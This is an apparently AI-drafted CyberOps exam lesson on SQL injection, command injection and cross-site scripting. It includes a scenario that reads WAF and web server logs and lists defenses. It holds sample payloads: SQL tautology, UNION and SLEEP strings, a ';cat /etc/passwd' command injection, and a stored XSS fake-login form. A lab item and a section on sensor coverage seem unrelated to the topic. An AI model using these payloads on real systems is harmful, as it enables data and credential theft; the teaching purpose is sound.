---
id: cbr-l-2.6
exam: cbrops
exam_version: "v1.2 (200-201 CCNACBR)"
objective_ids: [cbr-2.6]
lang: en
title: "Web application attacks: SQL injection, command injection and cross-site scripting"
summary: "How SQL injection, OS command injection and cross-site scripting (reflected, stored and DOM-based) work, what they look like in web and WAF logs, and the defenses that stop them."
origin: ai-draft
sources:
  - url: https://owasp.org/www-community/attacks/SQL_Injection
    title: "SQL Injection (OWASP)"
    checked: 2026-11-25
    expect: ["sql injection"]
  - url: https://owasp.org/www-community/attacks/Command_Injection
    title: "Command Injection (OWASP)"
    checked: 2026-11-25
    expect: ["command injection"]
  - url: https://owasp.org/www-community/attacks/xss/
    title: "Cross Site Scripting (OWASP)"
    checked: 2026-11-25
    expect: ["cross-site scripting"]
review:
  expert: { by: "", date: "" }
  second: { by: "", date: "" }
status: draft
---

:::brief Scenario
A regional insurer runs a customer portal where clients look up policies, upload documents and send messages to their agent. Over one weekend, the web application firewall (WAF) logs thousands of blocked requests, and on Monday a customer complains that a pop-up appeared on the message page asking her to re-enter her password. The SOC analyst is asked to go through the logs, identify which attacks were attempted, which might have succeeded, and what the developers should fix first.
:::

## What you need to know

### Why injection works

Web applications take input from users (form fields, URL parameters, headers, cookies, uploaded files) and use it to build database queries, operating system commands or web pages. If the application mixes untrusted input directly into code, an attacker can supply input that the system interprets as code. That is the root of injection attacks and cross-site scripting. OWASP lists injection among the most serious web application risks.

### SQL injection (SQLi)

**SQL injection** inserts SQL syntax into input that the application places into a database query. Example of a vulnerable query built by string concatenation:

```text
query = "SELECT * FROM policies WHERE policy_id = '" + input + "'"
input: 1' OR '1'='1
result: SELECT * FROM policies WHERE policy_id = '1' OR '1'='1'
```

The condition is always true, so the query returns every policy. Variants:

- **Union-based**: appends UNION SELECT to read other tables.
- **Error-based**: provokes database errors that reveal structure.
- **Blind (boolean or time-based)**: asks true/false questions or uses delays such as SLEEP to infer data when no output is shown.

Impact: data theft, data change or deletion, login bypass, sometimes command execution on the database server.

**Defenses**: parameterized queries (prepared statements), stored procedures used safely, input validation, least-privilege database accounts, WAF rules as an extra layer.

### Command injection

**OS command injection** occurs when an application passes user input to a system shell. Shell metacharacters such as `;`, `&&`, `|` and backticks let the attacker append commands.

```text
Application runs: ping -c 1 <user input>
input: 8.8.8.8; cat /etc/passwd
result: ping -c 1 8.8.8.8; cat /etc/passwd
```

Impact: the attacker runs commands with the application's privileges: read files, download malware, open a reverse shell. **Defenses**: avoid calling the shell; use safe library functions; allow-list input; run with least privilege.

### Cross-site scripting (XSS)

**Cross-site scripting** injects malicious script into pages that other users view. The script runs in the victim's browser with the site's trust, so it can read session cookies (unless protected), change the page, show fake login prompts, or act as the user.

| Type | How the script gets in | Example |
|---|---|---|
| Reflected | In a request parameter, echoed back in the response immediately | Malicious link with script in a search parameter |
| Stored (persistent) | Saved on the server and shown to every viewer | Script in a message, comment or profile field |
| DOM-based | Client-side script writes untrusted data into the page | JavaScript reads the URL fragment and inserts it as HTML |

**Defenses**: output encoding for the context (HTML, attribute, JavaScript), input validation, Content Security Policy, HttpOnly and Secure cookie flags, frameworks that escape output by default.

### Comparison

| Attack | Target interpreter | Runs where | Main impact |
|---|---|---|---|
| SQL injection | Database query | Database server | Data theft or change |
| Command injection | OS shell | Web or application server | Server takeover |
| XSS | Browser (HTML/JavaScript) | Victim's browser | Session theft, phishing, actions as user |

### Other injection-style attacks to recognize

The same root cause appears in other places. **LDAP injection** alters directory queries, **XML external entity (XXE)** attacks abuse XML parsers to read local files, and **path traversal** uses sequences such as `../` to reach files outside the web root. **Cross-site request forgery (CSRF)** is different: it tricks a logged-in user's browser into sending a request the user did not intend, and is stopped with anti-CSRF tokens and SameSite cookies. In logs, look for encoded characters such as `%27` (a single quote), `%3C` (`<`) and `%2e%2e%2f` (`../`), which attackers use to slip past simple filters.

## How it works in practice

The analyst reviews the weekend's WAF and web server logs.

```text
WAF log (blocked), Saturday
02:14:07 203.0.113.61 GET /policy?id=1'%20UNION%20SELECT%20username,password%20FROM%20users--  rule=SQLi-942100 action=BLOCK
02:14:09 203.0.113.61 GET /policy?id=1'%20AND%20SLEEP(5)--                                  rule=SQLi-942160 action=BLOCK
03:40:22 203.0.113.61 GET /tools/ping?host=10.0.0.1;cat%20/etc/passwd                        rule=RCE-932100 action=BLOCK

Web server log (allowed), Saturday
04:02:51 198.51.100.23 POST /messages/send  status=200  body contained:
  <img src=x onerror="document.body.innerHTML='<form action=https://login-portal[.]example ...'">
```

### Interpreting the findings

- The SQL injection attempts (union-based and time-based blind) were blocked by the WAF. The analyst still checks the database logs for slow queries around 02:14, in case a variant got through.
- The command injection attempt against the ping tool was blocked. But the existence of a ping tool that accepts a host parameter is a risk; the developers should confirm it does not pass input to a shell.
- The message containing an `onerror` handler was **allowed**. Because messages are stored and displayed to agents and customers, this is **stored XSS**. The script replaced the page with a fake login form posting to an external domain. That explains the customer's pop-up.

### Response

The SOC removes the malicious message, blocks the external domain at the proxy, resets passwords for anyone who submitted the fake form (identified from proxy logs showing posts to that domain), and opens a high-priority defect: encode message output and add a Content Security Policy. The WAF missed the payload because it was written in a form its rules did not match, which is a reminder that a WAF is a layer, not the fix.

```oca-lab
{
  "id": "cbrops-2-6-validate-sensor",
  "type": "branch",
  "title": "Validate the branch sensor path",
  "prompt": "A routing change coincides with fewer alerts. Interface counters show traffic on an alternate link that the sensor does not monitor.",
  "start": "health",
  "nodes": {
    "health": {
      "prompt": "What should the analyst establish first?",
      "choices": [
        {
          "label": "Declare the change successful because the sensor process reports healthy.",
          "verdict": "avoid",
          "outcome": "A healthy process can still receive an empty feed.",
          "explain": "Process health does not prove traffic coverage. The alternate-link counters indicate a plausible blind spot."
        },
        {
          "label": "Compare the intended route and sensor feed, then validate the path with approved test traffic and matching firewall logs.",
          "verdict": "best",
          "outcome": "The test checks whether traffic reaches the monitoring point.",
          "explain": "This directly tests whether the sensor receives the relevant traffic and checks the result against an independent control record.",
          "next": "repair"
        }
      ]
    },
    "repair": {
      "prompt": "The path test confirms the alternate link is missing from monitoring. What is the next action?",
      "choices": [
        {
          "label": "Request a documented mirror or approved sensor placement change, then repeat the same validation and record coverage.",
          "verdict": "best",
          "outcome": "The proposed change restores visibility through an approved path.",
          "explain": "A controlled network change restores the intended observation point and the repeated test provides evidence of the outcome."
        },
        {
          "label": "Disable the upstream ACL so all traffic reaches the old sensor.",
          "verdict": "avoid",
          "outcome": "Removing the ACL weakens traffic controls.",
          "explain": "Removing a control can expose systems and still may not correct the routing path. Fix monitoring through approved design changes."
        }
      ]
    }
  }
}
```

:::warning Common pitfalls
- **Relying on a WAF alone.** Fix the code with parameterized queries and output encoding.
- **Confusing reflected and stored XSS.** Stored XSS is saved and affects every viewer; reflected needs the victim to open a crafted link.
- **Assuming blocked means safe.** Check whether other variants were allowed.
- **Running applications as administrator or root.** Least privilege limits command injection damage.
- **Blacklisting characters.** Attackers encode around block lists; use allow lists and safe APIs.
:::

:::predict Following CHG-882, IDS alerts fell 70 percent, but interface counters show traffic on an unmonitored alternate link and the sensor health check is green. Does the alert drop demonstrate that risk fell?
No. A healthy process can still lack traffic visibility. Validate the monitored path with approved test traffic and compare route, mirror, and firewall logs. The alternate-link evidence supports a collection blind spot, so report monitoring coverage as degraded until the sensor receives the intended traffic.
:::

:::exam-lens Exam focus
- Describe SQL injection, command injection and XSS and how each works.
- Recognize each attack from log entries or payload examples.
- Distinguish reflected, stored and DOM-based XSS.
- Match each attack to its main defenses.
:::

### Evidence review and competing explanations

At branch B-17, a monitoring dashboard reports a sudden drop in IDS alerts after a routing change. One explanation is that the new policy blocked hostile traffic earlier. Another is that the sensor lost access to a traffic path. Change records show that an ACL was applied upstream, while interface counters show packets arriving on the alternate link that the sensor does not monitor. The firewall deny log contains a smaller number of blocked attempts, but that does not account for the full reduction. The analyst therefore avoids reporting improved security from a decrease in alerts alone. A sensor health check confirms it is running, which rules out a process failure but not a visibility gap. The network team validates the route and places a documented mirror on the permitted segment. Afterward, ordinary test traffic appears in the sensor and expected deny events match the firewall. This controlled validation distinguishes a functioning sensor from a sensor positioned where relevant traffic no longer passes. In an incident, absence of an alert can mean no event, a blocked event, a collection failure, or a blind spot. Record which of those explanations was tested and what evidence supports the chosen one. Do not disable controls to create visibility; use approved logging and monitoring points.

## Summary

- Injection happens when untrusted input is executed as code.
- SQL injection targets database queries; parameterized queries stop it.
- Command injection targets the OS shell; avoid the shell and use least privilege.
- XSS runs attacker script in victims' browsers; encode output and use CSP.
- WAF logs show attempts; confirm impact with application and database logs.
